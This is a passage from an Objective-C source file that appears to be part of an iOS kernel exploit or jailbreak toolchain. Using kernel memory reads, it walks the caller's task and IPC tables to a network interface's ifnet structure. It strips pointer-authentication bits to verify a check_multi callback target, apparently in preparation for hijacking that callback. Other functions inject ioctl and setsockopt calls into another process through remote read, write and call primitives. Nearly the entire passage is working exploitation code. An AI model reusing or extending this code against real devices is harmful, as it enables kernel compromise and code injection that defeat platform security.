        off_ipc_port_ip_kobject == 0x50 && sizeof_ipc_entry == 0x18;
    report[@"createdInterfaceObservationOffsetsExact"] = @(offsetsExact);
    report[@"createdInterfaceObservationTaskItkSpaceOffset"] = @(
        off_task_itk_space);
    report[@"createdInterfaceObservationIPCSpaceTableOffset"] = @(
        off_ipc_space_is_table);
    report[@"createdInterfaceObservationIPCPortKobjectOffset"] = @(
        off_ipc_port_ip_kobject);
    report[@"createdInterfaceObservationIPCEntrySize"] = @(
        sizeof_ipc_entry);

    struct mach_header_64 kernelHeader = {0};
    BOOL kernelHeaderRead = offsetsExact &&
        CNDPhysicalBluetoothSelectorReadChecked(
            g_kernel_base, &kernelHeader, sizeof(kernelHeader),
            &readAttempts, &readSuccesses);
    BOOL kernelHeaderExact = kernelHeaderRead &&
        kernelHeader.magic == MH_MAGIC_64 &&
        kernelHeader.filetype == MH_FILESET;
    report[@"createdInterfaceObservationKernelHeaderRead"] = @(
        kernelHeaderRead);
    report[@"createdInterfaceObservationKernelHeaderMagic"] = @(
        kernelHeader.magic);
    report[@"createdInterfaceObservationKernelHeaderFiletype"] = @(
        kernelHeader.filetype);
    report[@"createdInterfaceObservationKernelHeaderExact"] = @(
        kernelHeaderExact);

    uint64_t selfProc = proc_self();
    uint64_t selfTask = task_self();
    uint32_t observedPID = 0;
    uint64_t procRORaw = 0;
    uint64_t procRO = 0;
    uint64_t procTaskRaw = 0;
    uint64_t procTask = 0;
    BOOL selfObjectsPlausible =
        CNDPhysicalBluetoothSelectorKernelObject(selfProc) &&
        CNDPhysicalBluetoothSelectorKernelObject(selfTask);
    BOOL selfIdentityRead = selfObjectsPlausible &&
        CNDPhysicalBluetoothSelectorReadChecked(
            selfProc + off_proc_p_pid, &observedPID, sizeof(observedPID),
            &readAttempts, &readSuccesses) &&
        CNDPhysicalBluetoothSelectorReadU64Checked(
            selfProc + off_proc_p_proc_ro, &procRORaw,
            &readAttempts, &readSuccesses);
    if (selfIdentityRead) {
        procRO = CNDPhysicalBluetoothSelectorStripDataPointer(procRORaw);
        selfIdentityRead =
            CNDPhysicalBluetoothSelectorKernelObject(procRO) &&
            CNDPhysicalBluetoothSelectorReadU64Checked(
                procRO + off_proc_ro_pr_task, &procTaskRaw,
                &readAttempts, &readSuccesses);
    }
    if (selfIdentityRead) {
        procTask = CNDPhysicalBluetoothSelectorStripDataPointer(procTaskRaw);
    }
    BOOL selfIdentityExact = selfIdentityRead &&
        observedPID == (uint32_t)callerPID && procTask == selfTask;
    report[@"createdInterfaceObservationSelfProc"] =
        CNDPhysicalBluetoothBrokerHex(selfProc);
    report[@"createdInterfaceObservationSelfTask"] =
        CNDPhysicalBluetoothBrokerHex(selfTask);
    report[@"createdInterfaceObservationProcTask"] =
        CNDPhysicalBluetoothBrokerHex(procTask);
    report[@"createdInterfaceObservationPID"] = @(observedPID);
    report[@"createdInterfaceObservationProcessIdentityExact"] = @(
        selfIdentityExact);

    uint64_t spaceRaw = 0;
    uint64_t space = 0;
    uint64_t tableRaw = 0;
    uint64_t table = 0;
    uint64_t ipcEntry = 0;
    uint64_t portObjectRaw = 0;
    uint64_t portObject = 0;
    uint64_t portKobjectRaw = 0;
    uint64_t portKobject = 0;
    BOOL ipcResolved = selfIdentityExact && MACH_PORT_VALID(interfaceService) &&
        CNDPhysicalBluetoothSelectorReadU64Checked(
            selfTask + off_task_itk_space, &spaceRaw,
            &readAttempts, &readSuccesses);
    if (ipcResolved) {
        space = CNDPhysicalBluetoothSelectorStripDataPointer(spaceRaw);
        ipcResolved = CNDPhysicalBluetoothSelectorKernelObject(space) &&
            CNDPhysicalBluetoothSelectorReadU64Checked(
                space + off_ipc_space_is_table, &tableRaw,
                &readAttempts, &readSuccesses);
    }
    if (ipcResolved) {
        table = CNDPhysicalBluetoothSelectorDecodeSMRPointer(tableRaw);
        uint64_t entryIndex = ((uint64_t)interfaceService) >> 8;
        ipcResolved = CNDPhysicalBluetoothSelectorKernelObject(table) &&
            entryIndex <= (UINT64_MAX - table) / sizeof_ipc_entry;
        if (ipcResolved) {
            ipcEntry = table + entryIndex * sizeof_ipc_entry;
            ipcResolved = CNDPhysicalBluetoothSelectorKernelObject(ipcEntry) &&
                CNDPhysicalBluetoothSelectorReadU64Checked(
                    ipcEntry + off_ipc_entry_ie_object, &portObjectRaw,
                    &readAttempts, &readSuccesses);
        }
    }
    if (ipcResolved) {
        portObject = CNDPhysicalBluetoothSelectorStripDataPointer(
            portObjectRaw);
        ipcResolved = CNDPhysicalBluetoothSelectorKernelObject(portObject) &&
            CNDPhysicalBluetoothSelectorReadU64Checked(
                portObject + off_ipc_port_ip_kobject, &portKobjectRaw,
                &readAttempts, &readSuccesses);
    }
    if (ipcResolved) {
        portKobject = CNDPhysicalBluetoothSelectorStripDataPointer(
            portKobjectRaw);
        ipcResolved = CNDPhysicalBluetoothSelectorKernelObject(portKobject);
    }
    report[@"createdInterfaceObservationIPCSpace"] =
        CNDPhysicalBluetoothBrokerHex(space);
    report[@"createdInterfaceObservationIPCTable"] =
        CNDPhysicalBluetoothBrokerHex(table);
    report[@"createdInterfaceObservationIPCEntry"] =
        CNDPhysicalBluetoothBrokerHex(ipcEntry);
    report[@"createdInterfaceObservationPortObject"] =
        CNDPhysicalBluetoothBrokerHex(portObject);
    report[@"createdInterfaceObservationPortKobject"] =
        CNDPhysicalBluetoothBrokerHex(portKobject);
    report[@"createdInterfaceObservationIPCResolved"] = @(ipcResolved);

    uint64_t wrappedObjectRaw = 0;
    uint64_t wrappedObject = 0;
    uint64_t interfaceObject = 0;
    uint64_t backingIfnetRaw = 0;
    uint64_t backingIfnet = 0;
    NSString *resolutionPath = @"unresolved";
    BOOL wrapperRead = ipcResolved &&
        CNDPhysicalBluetoothSelectorReadU64Checked(
            portKobject + CNDPhysicalBluetoothSelectorIOMachPortObjectOffset,
            &wrappedObjectRaw, &readAttempts, &readSuccesses);
    if (wrapperRead) {
        wrappedObject = CNDPhysicalBluetoothSelectorStripDataPointer(
            wrappedObjectRaw);
        if (CNDPhysicalBluetoothSelectorKernelObject(wrappedObject) &&
            CNDPhysicalBluetoothSelectorReadU64Checked(
                wrappedObject +
                    CNDPhysicalBluetoothSelectorInterfaceIfnetOffset,
                &backingIfnetRaw, &readAttempts, &readSuccesses)) {
            backingIfnet = CNDPhysicalBluetoothSelectorStripDataPointer(
                backingIfnetRaw);
            if (CNDPhysicalBluetoothSelectorKernelObject(backingIfnet)) {
                interfaceObject = wrappedObject;
                resolutionPath = @"iomachport-wrapper+0x20";
            }
        }
    }
    if (!CNDPhysicalBluetoothSelectorKernelObject(interfaceObject) &&
        ipcResolved &&
        CNDPhysicalBluetoothSelectorReadU64Checked(
            portKobject + CNDPhysicalBluetoothSelectorInterfaceIfnetOffset,
            &backingIfnetRaw, &readAttempts, &readSuccesses)) {
        backingIfnet = CNDPhysicalBluetoothSelectorStripDataPointer(
            backingIfnetRaw);
        if (CNDPhysicalBluetoothSelectorKernelObject(backingIfnet)) {
            interfaceObject = portKobject;
            resolutionPath = @"direct-kobject";
        }
    }
    BOOL interfaceObjectResolved =
        CNDPhysicalBluetoothSelectorKernelObject(interfaceObject) &&
        CNDPhysicalBluetoothSelectorKernelObject(backingIfnet);
    report[@"createdInterfaceObservationKernelObject"] =
        CNDPhysicalBluetoothBrokerHex(interfaceObject);
    report[@"createdInterfaceObservationKernelObjectPath"] = resolutionPath;
    report[@"createdInterfaceObservationBackingIfnetRaw"] =
        CNDPhysicalBluetoothBrokerHex(backingIfnetRaw);
    report[@"createdInterfaceObservationBackingIfnet"] =
        CNDPhysicalBluetoothBrokerHex(backingIfnet);
    report[@"createdInterfaceObservationKernelObjectResolved"] = @(
        interfaceObjectResolved);

    uint64_t checkMultiRaw = 0;
    uint64_t legacyIfOutputRaw = 0;
    uint64_t protoHashCount = 0;
    uint64_t protoHashRaw = 0;
    BOOL callbackFieldsRead = interfaceObjectResolved &&
        CNDPhysicalBluetoothSelectorReadU64Checked(
            backingIfnet +
                CNDPhysicalBluetoothSelectorIfnetCheckMultiOffset,
            &checkMultiRaw, &readAttempts, &readSuccesses) &&
        CNDPhysicalBluetoothSelectorReadU64Checked(
            backingIfnet +
                CNDPhysicalBluetoothSelectorLegacyIfOutputOffset,
            &legacyIfOutputRaw, &readAttempts, &readSuccesses) &&
        CNDPhysicalBluetoothSelectorReadU64Checked(
            backingIfnet +
                CNDPhysicalBluetoothSelectorIfnetProtoHashCountOffset,
            &protoHashCount, &readAttempts, &readSuccesses) &&
        CNDPhysicalBluetoothSelectorReadU64Checked(
            backingIfnet +
                CNDPhysicalBluetoothSelectorIfnetProtoHashOffset,
            &protoHashRaw, &readAttempts, &readSuccesses);
    uint64_t checkMultiTarget = checkMultiRaw
        ? CNDPhysicalBluetoothSelectorStripInstructionPointer(checkMultiRaw)
        : 0;
    uint32_t expectedEntryInstruction = 0;
    BOOL expectedEntryRead = kernelHeaderExact &&
        CNDPhysicalBluetoothSelectorReadChecked(
            expectedTarget, &expectedEntryInstruction,
            sizeof(expectedEntryInstruction),
            &readAttempts, &readSuccesses);
    BOOL expectedEntryExact = expectedEntryRead &&
        expectedEntryInstruction ==
            CNDPhysicalBluetoothSelectorExpectedBTIC;
    BOOL looksPACEncoded = callbackFieldsRead && checkMultiRaw != 0 &&
        checkMultiRaw != checkMultiTarget &&
        CNDPhysicalBluetoothSelectorVirtualAddress(checkMultiTarget);
    BOOL targetExact = callbackFieldsRead &&
        checkMultiTarget == expectedTarget;
    BOOL expectedCallbackObserved = offsetsExact && kernelHeaderExact &&
        selfIdentityExact && ipcResolved && interfaceObjectResolved &&
        callbackFieldsRead && expectedEntryExact && looksPACEncoded &&
        targetExact;
    BOOL stockCallbackObserved = expectedCallbackObserved &&
        [expectedKind isEqualToString:@"stock-ether-check-multi"] &&
        expectedTarget ==
            CNDPhysicalBluetoothSelectorStaticEtherCheckMulti + g_kernel_slide;
    report[@"createdInterfaceObservationCheckMultiOffset"] = @(
        CNDPhysicalBluetoothSelectorIfnetCheckMultiOffset);
    report[@"createdInterfaceObservationLegacyWrongOffset"] = @(
        CNDPhysicalBluetoothSelectorLegacyIfOutputOffset);
    report[@"createdInterfaceObservationCheckMultiField"] =
        CNDPhysicalBluetoothBrokerHex(
            backingIfnet +
                CNDPhysicalBluetoothSelectorIfnetCheckMultiOffset);
    report[@"createdInterfaceObservationCheckMultiRaw"] =
        CNDPhysicalBluetoothBrokerHex(checkMultiRaw);
    report[@"createdInterfaceObservationCheckMultiTarget"] =
        CNDPhysicalBluetoothBrokerHex(checkMultiTarget);
    report[@"createdInterfaceObservationExpectedCallbackTarget"] =
        CNDPhysicalBluetoothBrokerHex(expectedTarget);
    report[@"createdInterfaceObservationExpectedCallbackKind"] =
        expectedKind ?: @"";
    report[@"createdInterfaceObservationExpectedEntryInstruction"] =
        CNDPhysicalBluetoothBrokerHex(expectedEntryInstruction);
    report[@"createdInterfaceObservationExpectedEntryExact"] = @(
        expectedEntryExact);
    report[@"createdInterfaceObservationLegacyIfOutputRaw"] =
        CNDPhysicalBluetoothBrokerHex(legacyIfOutputRaw);
    report[@"createdInterfaceObservationProtoHashCount"] =
        CNDPhysicalBluetoothBrokerHex(protoHashCount);
    report[@"createdInterfaceObservationProtoHashRaw"] =
        CNDPhysicalBluetoothBrokerHex(protoHashRaw);
    report[@"createdInterfaceObservationCallbackFieldsRead"] = @(
        callbackFieldsRead);
    report[@"createdInterfaceObservationCheckMultiLooksPACEncoded"] = @(
        looksPACEncoded);
    report[@"createdInterfaceObservationCheckMultiTargetExact"] = @(
        targetExact);
    report[@"createdInterfaceObservationExpectedCallbackObserved"] = @(
        expectedCallbackObserved);
    report[@"createdInterfaceObservationStockCallbackObserved"] = @(
        stockCallbackObserved);
    report[@"createdInterfaceObservationCheckedReadAttempts"] = @(
        readAttempts);
    report[@"createdInterfaceObservationCheckedReadSuccesses"] = @(
        readSuccesses);
    if (expectedCallbackObserved) {
        if (interfaceObjectOut) *interfaceObjectOut = interfaceObject;
        if (backingIfnetOut) *backingIfnetOut = backingIfnet;
    }
    return expectedCallbackObserved;
}

static BOOL CNDPhysicalBluetoothSelectorObserveCreatedInterfaceCallback(
    uint64_t expectedRegistryID, NSString *expectedBSDName, pid_t callerPID,
    uint64_t expectedTarget, NSString *expectedKind,
    NSMutableDictionary<NSString *, id> *report,
    uint64_t *interfaceObjectOut, uint64_t *backingIfnetOut)
{
    if (interfaceObjectOut) *interfaceObjectOut = 0;
    if (backingIfnetOut) *backingIfnetOut = 0;
    report[@"createdInterfaceObservationAttempted"] = @YES;
    io_service_t service =
        CNDPhysicalBluetoothSelectorCopyExactInterfaceService(
            expectedRegistryID, expectedBSDName, report);
    BOOL observed = MACH_PORT_VALID(service) &&
        CNDPhysicalBluetoothSelectorObserveExpectedCallback(
            service, callerPID, expectedTarget, expectedKind, report,
            interfaceObjectOut, backingIfnetOut);
    kern_return_t releaseResult = MACH_PORT_VALID(service)
        ? IOObjectRelease(service) : KERN_SUCCESS;
    report[@"createdInterfaceObservationServiceReleaseResult"] = @(
        releaseResult);
    report[@"createdInterfaceObservationServiceReleased"] = @(
        releaseResult == KERN_SUCCESS);
    report[@"createdInterfaceExpectedCheckMultiObserved"] = @(
        observed && releaseResult == KERN_SUCCESS);
    report[@"createdInterfaceStockCheckMultiObserved"] = @(
        observed && releaseResult == KERN_SUCCESS &&
        [expectedKind isEqualToString:@"stock-ether-check-multi"]);
    return observed && releaseResult == KERN_SUCCESS;
}

static int CNDPhysicalBluetoothSelectorRemoteIntResult(uint64_t raw)
{
    return (int32_t)(uint32_t)raw;
}

#if 0
/* Schema 9 name-based ifreq route retained only as historical source context.
 * XNU ifunit_extract makes c26<unit> names structurally unaddressable, so
 * schema 10 compiles no caller or helper for this path. */
static BOOL CNDPhysicalBluetoothSelectorRemoteIoctl(
    int socketFD, unsigned long command, uint64_t requestAddress,
    uint64_t errnoAddress, NSString *reportPrefix,
    NSMutableDictionary<NSString *, id> *report,
    const struct ifreq *pristineRequest,
    int *resultOut, int *errnoOut)
{
    if (resultOut) *resultOut = -1;
    if (errnoOut) *errnoOut = 0;
    if (socketFD < 0 || requestAddress == 0 || errnoAddress == 0 ||
        reportPrefix.length == 0 || report == nil ||
        pristineRequest == NULL ||
        !remote_call_current_success()) {
        return NO;
    }

    BOOL requestWritten = remote_write(
        requestAddress, pristineRequest, sizeof(*pristineRequest));
    struct ifreq requestReadback = {0};
    BOOL requestRead = requestWritten && remote_read(
        requestAddress, &requestReadback, sizeof(requestReadback));
    BOOL requestBytesExact = requestRead && memcmp(
        &requestReadback, pristineRequest, sizeof(requestReadback)) == 0;
    size_t expectedNameLength = strnlen(
        pristineRequest->ifr_name, IFNAMSIZ);
    size_t readbackNameLength = requestRead
        ? strnlen(requestReadback.ifr_name, IFNAMSIZ) : IFNAMSIZ;
    BOOL expectedNameTerminated = expectedNameLength < IFNAMSIZ;
    BOOL readbackNameTerminated = readbackNameLength < IFNAMSIZ;
    NSString *expectedName = expectedNameTerminated
        ? [[NSString alloc] initWithBytes:pristineRequest->ifr_name
            length:expectedNameLength encoding:NSUTF8StringEncoding]
        : nil;
    NSString *readbackName = readbackNameTerminated
        ? [[NSString alloc] initWithBytes:requestReadback.ifr_name
            length:readbackNameLength encoding:NSUTF8StringEncoding]
        : nil;
    BOOL requestNameExact = expectedName.length > 0 &&
        readbackName.length > 0 &&
        [readbackName isEqualToString:expectedName];
    BOOL requestValidationPassed = requestWritten && requestRead &&
        requestBytesExact && expectedNameTerminated &&
        readbackNameTerminated && requestNameExact;

    report[[reportPrefix stringByAppendingString:@"RequestWritten"]] = @(
        requestWritten);
    report[[reportPrefix stringByAppendingString:@"RequestRead"]] = @(
        requestRead);
    report[[reportPrefix stringByAppendingString:@"RequestBytesExact"]] = @(
        requestBytesExact);
    report[[reportPrefix stringByAppendingString:@"ExpectedRequestName"]] =
        expectedName ?: @"";
    report[[reportPrefix stringByAppendingString:@"RequestReadbackName"]] =
        readbackName ?: @"";
    report[[reportPrefix stringByAppendingString:
        @"RequestReadbackNameTerminated"]] = @(readbackNameTerminated);
    report[[reportPrefix stringByAppendingString:@"RequestNameExact"]] = @(
        requestNameExact);
    report[[reportPrefix stringByAppendingString:@"RequestReadbackHex"]] =
        requestRead ? CNDPhysicalBluetoothSelectorDataHex(
            [NSData dataWithBytes:&requestReadback
                length:sizeof(requestReadback)]) : @"";
    report[[reportPrefix stringByAppendingString:
        @"RequestValidationPassed"]] = @(requestValidationPassed);
    if (!requestValidationPassed) {
        report[[reportPrefix stringByAppendingString:@"Command"]] = @(
            (uint64_t)command);
        report[[reportPrefix stringByAppendingString:@"RequestAddress"]] =
            CNDPhysicalBluetoothBrokerHex(requestAddress);
        report[[reportPrefix stringByAppendingString:@"ErrnoCleared"]] = @NO;
        report[[reportPrefix stringByAppendingString:@"CallHealthy"]] = @NO;
        report[[reportPrefix stringByAppendingString:@"Result"]] = @(-1);
        report[[reportPrefix stringByAppendingString:@"Errno"]] = @(0);
        report[[reportPrefix stringByAppendingString:@"ErrnoCaptured"]] = @NO;
        return NO;
    }

    int clearedErrno = 0;
    BOOL errnoCleared = remote_write(
        errnoAddress, &clearedErrno, sizeof(clearedErrno));
    uint64_t rawResult = errnoCleared ? do_remote_call_stable(
        CND_BT_BROKER_CALL_TIMEOUT_MS, "ioctl",
        (uint64_t)(uint32_t)socketFD, (uint64_t)command,
        requestAddress, 0, 0, 0, 0, 0) : UINT64_MAX;
    BOOL callHealthy = errnoCleared && remote_call_current_success();
    int result = CNDPhysicalBluetoothSelectorRemoteIntResult(rawResult);
    int capturedErrno = 0;
    BOOL errnoCaptured = callHealthy && remote_read(
        errnoAddress, &capturedErrno, sizeof(capturedErrno));

    report[[reportPrefix stringByAppendingString:@"Command"]] = @(
        (uint64_t)command);
    report[[reportPrefix stringByAppendingString:@"RequestAddress"]] =
        CNDPhysicalBluetoothBrokerHex(requestAddress);
    report[[reportPrefix stringByAppendingString:@"ErrnoCleared"]] = @(
        errnoCleared);
    report[[reportPrefix stringByAppendingString:@"CallHealthy"]] = @(
        callHealthy);
    report[[reportPrefix stringByAppendingString:@"Result"]] = @(result);
    report[[reportPrefix stringByAppendingString:@"Errno"]] = @(
        capturedErrno);
    report[[reportPrefix stringByAppendingString:@"ErrnoCaptured"]] = @(
        errnoCaptured);
    if (resultOut) *resultOut = result;
    if (errnoOut) *errnoOut = capturedErrno;
    return errnoCleared && callHealthy && errnoCaptured;
}

static BOOL CNDPhysicalBluetoothSelectorWaitForBSDInterface(
    int socketFD, uint64_t flagsRequestAddress, uint64_t errnoAddress,
    const struct ifreq *pristineRequest,
    uint64_t targetTask, mach_port_name_t targetConnection,
    uint64_t expectedInterfaceObject, uint64_t expectedIfnet,
    NSString *expectedBSDName,
    NSMutableArray<NSDictionary<NSString *, id> *> *lifecycleTimeline,
    NSMutableDictionary<NSString *, id> *report,
    struct ifreq *observedRequestOut)
{
    if (observedRequestOut) memset(observedRequestOut, 0,
        sizeof(*observedRequestOut));
    if (socketFD < 0 || flagsRequestAddress == 0 || errnoAddress == 0 ||
        pristineRequest == NULL || lifecycleTimeline == nil ||
        report == nil) {
        return NO;
    }

    NSMutableArray<NSDictionary<NSString *, id> *> *observations =
        [NSMutableArray array];
    unsigned int requestWrites = 0;
    unsigned int requestReads = 0;
    unsigned int exactRequestReadbacks = 0;
    unsigned int validatedIoctlCalls = 0;
    unsigned int attempts = 0;
    unsigned int retries = 0;
    unsigned int nonENXIORetries = 0;
    int finalResult = -1;
    int finalErrno = 0;
    BOOL reached = NO;
    BOOL responseRead = NO;
    BOOL transportHealthy = remote_call_current_success();
    NSDictionary<NSString *, id> *lookupJoinBefore =
        CNDPhysicalBluetoothSelectorCaptureIfnetLookupJoin(
            @"before-bsd-readiness", expectedIfnet, expectedBSDName);

    for (unsigned int attempt = 0;
         attempt < CND_BT_SELECTOR_BSD_READY_POLLS && transportHealthy;
         attempt++) {
        attempts++;
        NSMutableDictionary<NSString *, id> *observation =
            [NSMutableDictionary dictionary];
        observation[@"attempt"] = @(attempt + 1);
        report[@"ioctlAttempted"] = @YES;
        BOOL callCompleted = CNDPhysicalBluetoothSelectorRemoteIoctl(
            socketFD, SIOCGIFFLAGS, flagsRequestAddress, errnoAddress,
            @"ioctl", observation, pristineRequest,
            &finalResult, &finalErrno);
        BOOL requestWritten =
            [observation[@"ioctlRequestWritten"] boolValue];
        BOOL requestRead =
            [observation[@"ioctlRequestRead"] boolValue];
        BOOL requestReadbackExact =
            [observation[@"ioctlRequestBytesExact"] boolValue] &&
            [observation[@"ioctlRequestNameExact"] boolValue] &&
            [observation[@"ioctlRequestValidationPassed"] boolValue];
        if (requestWritten) requestWrites++;
        if (requestRead) requestReads++;
        if (requestReadbackExact) exactRequestReadbacks++;
        if ([observation[@"ioctlRequestValidationPassed"] boolValue]) {
            validatedIoctlCalls++;
        }
        observation[@"pristineRequestWritten"] = @(requestWritten);
        observation[@"pristineRequestRead"] = @(requestRead);
        observation[@"pristineRequestReadbackExact"] = @(
            requestReadbackExact);
        observation[@"callCompleted"] = @(callCompleted);
        transportHealthy = remote_call_current_success();
        observation[@"transportHealthy"] = @(transportHealthy);

        NSString *timelineStage = [NSString stringWithFormat:
            @"bsd-readiness-attempt-%02u", attempt + 1];
        NSMutableDictionary<NSString *, id> *timelineSample =
            [CNDPhysicalBluetoothSelectorCaptureLifecycleSample(
                timelineStage, targetTask, targetConnection,
                expectedInterfaceObject) mutableCopy];
        timelineSample[@"readinessAttempt"] = @(attempt + 1);
        timelineSample[@"readinessCallCompleted"] = @(callCompleted);
        timelineSample[@"readinessResult"] = @(finalResult);
        timelineSample[@"readinessErrno"] = @(finalErrno);
        [lifecycleTimeline addObject:[timelineSample copy]];
        observation[@"lifecycleTimelineChainExact"] =
            timelineSample[@"chainExact"] ?: @NO;

        if (callCompleted && finalResult == 0) {
            struct ifreq observedRequest = {0};
            responseRead = remote_read(
                flagsRequestAddress, &observedRequest,
                sizeof(observedRequest));
            transportHealthy = remote_call_current_success();
            observation[@"transportHealthy"] = @(transportHealthy);
            observation[@"responseRead"] = @(responseRead);
            observation[@"returnedFlags"] = @(
                responseRead ? (uint16_t)observedRequest.ifr_flags : 0);
            observation[@"retryableENXIO"] = @NO;
            observation[@"retryScheduled"] = @NO;
            reached = responseRead;
            if (reached && observedRequestOut) {
                *observedRequestOut = observedRequest;
            }
            [observations addObject:[observation copy]];
            break;
        }

        BOOL retryableENXIO = callCompleted && finalResult == -1 &&
            finalErrno == ENXIO;
        BOOL retryScheduled = retryableENXIO &&
            attempt + 1 < CND_BT_SELECTOR_BSD_READY_POLLS &&
            transportHealthy;
        observation[@"retryableENXIO"] = @(retryableENXIO);
        observation[@"retryScheduled"] = @(retryScheduled);
        [observations addObject:[observation copy]];
        if (!retryScheduled) break;

        retries++;
        usleep(CND_BT_SELECTOR_BSD_READY_POLL_US);
    }

    NSDictionary<NSString *, id> *lookupJoinAfter =
        CNDPhysicalBluetoothSelectorCaptureIfnetLookupJoin(
            @"after-bsd-readiness", expectedIfnet, expectedBSDName);
    BOOL lookupJoinExact =
        [lookupJoinBefore[@"lookupJoinExact"] boolValue] &&
        [lookupJoinAfter[@"lookupJoinExact"] boolValue];

    NSDictionary<NSString *, id> *last = observations.lastObject ?: @{};
    for (NSString *suffix in @[
             @"Command", @"RequestAddress", @"RequestWritten",
             @"RequestRead", @"RequestBytesExact",
             @"ExpectedRequestName", @"RequestReadbackName",
             @"RequestReadbackNameTerminated", @"RequestNameExact",
             @"RequestReadbackHex", @"RequestValidationPassed",
             @"ErrnoCleared", @"CallHealthy", @"Result", @"Errno",
             @"ErrnoCaptured"]) {
        NSString *sourceKey = [@"ioctl" stringByAppendingString:suffix];
        NSString *destinationKey =
            [@"callbackConsumptionFlagsBefore" stringByAppendingString:suffix];
        if (last[sourceKey] != nil) report[destinationKey] = last[sourceKey];
    }
    report[@"callbackConsumptionBSDReadinessMaxAttempts"] = @(
        CND_BT_SELECTOR_BSD_READY_POLLS);
    report[@"callbackConsumptionBSDReadinessPollUS"] = @(
        CND_BT_SELECTOR_BSD_READY_POLL_US);
    report[@"callbackConsumptionBSDReadinessAttempts"] = @(attempts);
    report[@"callbackConsumptionBSDReadinessRetries"] = @(retries);
    report[@"callbackConsumptionBSDReadinessNonENXIORetryCount"] = @(
        nonENXIORetries);
    report[@"callbackConsumptionBSDReadinessOnlyENXIORetried"] = @(
        nonENXIORetries == 0);
    report[@"callbackConsumptionBSDReadinessRequestWrites"] = @(
        requestWrites);
    report[@"callbackConsumptionBSDReadinessRequestRewrittenEveryAttempt"] = @(
        attempts > 0 && requestWrites == attempts);
    report[@"callbackConsumptionBSDReadinessRequestReadEveryAttempt"] = @(
        attempts > 0 && requestReads == attempts);
    report[@"callbackConsumptionBSDReadinessRequestReadbackExactEveryAttempt"] = @(
        attempts > 0 && exactRequestReadbacks == attempts);
    report[@"callbackConsumptionBSDReadinessValidatedIoctlCalls"] = @(
        validatedIoctlCalls);
    report[@"callbackConsumptionBSDReadinessEveryIoctlReadbackGated"] = @(
        attempts > 0 && validatedIoctlCalls == attempts);
    report[@"callbackConsumptionIfnetLookupJoinBefore"] = lookupJoinBefore;
    report[@"callbackConsumptionIfnetLookupJoinAfter"] = lookupJoinAfter;
    report[@"callbackConsumptionIfnetLookupJoinExact"] = @(
        lookupJoinExact);
    report[@"callbackConsumptionBSDReadinessBounded"] = @(
        attempts > 0 && attempts <= CND_BT_SELECTOR_BSD_READY_POLLS);
    report[@"callbackConsumptionBSDReadinessObservations"] = observations;
    report[@"callbackConsumptionBSDReadinessTransportHealthy"] = @(
        transportHealthy);
    report[@"callbackConsumptionBSDReadinessReached"] = @(reached);
    report[@"callbackConsumptionBSDReadinessTimedOut"] = @(
        !reached && attempts == CND_BT_SELECTOR_BSD_READY_POLLS &&
        finalResult == -1 && finalErrno == ENXIO);
    report[@"callbackConsumptionFlagsBeforeRead"] = @(responseRead);
    return reached;
}
#endif

static BOOL CNDPhysicalBluetoothSelectorRemoteSetSockOpt(
    int socketFD, int level, int option, uint64_t requestAddress,
    socklen_t requestLength, uint64_t errnoAddress,
    NSString *reportPrefix, NSMutableDictionary<NSString *, id> *report,
    const void *pristineRequest, int *resultOut, int *errnoOut)
{
    if (resultOut) *resultOut = -1;
    if (errnoOut) *errnoOut = 0;
    if (socketFD < 0 || requestAddress == 0 || requestLength == 0 ||
        requestLength > sizeof(struct group_req) || errnoAddress == 0 ||
        reportPrefix.length == 0 || report == nil ||
        pristineRequest == NULL || !remote_call_current_success()) {
        return NO;
    }

    BOOL requestWritten = remote_write(
        requestAddress, pristineRequest, requestLength);
    uint8_t requestReadback[sizeof(struct group_req)] = {0};
    BOOL requestRead = requestWritten && remote_read(
        requestAddress, requestReadback, requestLength);
    BOOL requestBytesExact = requestRead && memcmp(
        requestReadback, pristineRequest, requestLength) == 0;
    report[[reportPrefix stringByAppendingString:@"RequestWritten"]] = @(
        requestWritten);
    report[[reportPrefix stringByAppendingString:@"RequestRead"]] = @(
        requestRead);
    report[[reportPrefix stringByAppendingString:@"RequestBytesExact"]] = @(
        requestBytesExact);
    report[[reportPrefix stringByAppendingString:@"RequestReadbackHex"]] =
        requestRead ? CNDPhysicalBluetoothSelectorDataHex(
            [NSData dataWithBytes:requestReadback length:requestLength]) : @"";
    report[[reportPrefix stringByAppendingString:
        @"RequestValidationPassed"]] = @(
            requestWritten && requestRead && requestBytesExact);
    report[[reportPrefix stringByAppendingString:@"Level"]] = @(level);
    report[[reportPrefix stringByAppendingString:@"Option"]] = @(option);
    report[[reportPrefix stringByAppendingString:@"RequestAddress"]] =
        CNDPhysicalBluetoothBrokerHex(requestAddress);
    report[[reportPrefix stringByAppendingString:@"RequestLength"]] = @(
        requestLength);
    if (!requestWritten || !requestRead || !requestBytesExact) {
        report[[reportPrefix stringByAppendingString:@"ErrnoCleared"]] = @NO;
        report[[reportPrefix stringByAppendingString:@"CallHealthy"]] = @NO;
        report[[reportPrefix stringByAppendingString:@"Result"]] = @(-1);
        report[[reportPrefix stringByAppendingString:@"Errno"]] = @(0);
        report[[reportPrefix stringByAppendingString:@"ErrnoCaptured"]] = @NO;
        return NO;
    }

    int clearedErrno = 0;
    BOOL errnoCleared = remote_write(
        errnoAddress, &clearedErrno, sizeof(clearedErrno));
    uint64_t rawResult = errnoCleared ? do_remote_call_stable(
        CND_BT_BROKER_CALL_TIMEOUT_MS, "setsockopt",
        (uint64_t)(uint32_t)socketFD, (uint64_t)(uint32_t)level,
        (uint64_t)(uint32_t)option, requestAddress,
        (uint64_t)requestLength, 0, 0, 0) : UINT64_MAX;
    BOOL callHealthy = errnoCleared && remote_call_current_success();
    int result = CNDPhysicalBluetoothSelectorRemoteIntResult(rawResult);
    int capturedErrno = 0;
    BOOL errnoCaptured = callHealthy && remote_read(
        errnoAddress, &capturedErrno, sizeof(capturedErrno));
    report[[reportPrefix stringByAppendingString:@"ErrnoCleared"]] = @(
        errnoCleared);
    report[[reportPrefix stringByAppendingString:@"CallHealthy"]] = @(
        callHealthy);
    report[[reportPrefix stringByAppendingString:@"Result"]] = @(result);
    report[[reportPrefix stringByAppendingString:@"Errno"]] = @(
        capturedErrno);
    report[[reportPrefix stringByAppendingString:@"ErrnoCaptured"]] = @(
        errnoCaptured);
    if (resultOut) *resultOut = result;
    if (errnoOut) *errnoOut = capturedErrno;
    return errnoCleared && callHealthy && errnoCaptured;
}

static BOOL CNDPhysicalBluetoothSelectorConsumeChosenCallback(
    uint64_t remoteScratch, uint64_t expectedRegistryID,
    NSString *expectedBSDName, uint32_t nonce, pid_t callerPID,
    uint64_t expectedCallbackTarget, NSString *expectedCallbackKind,
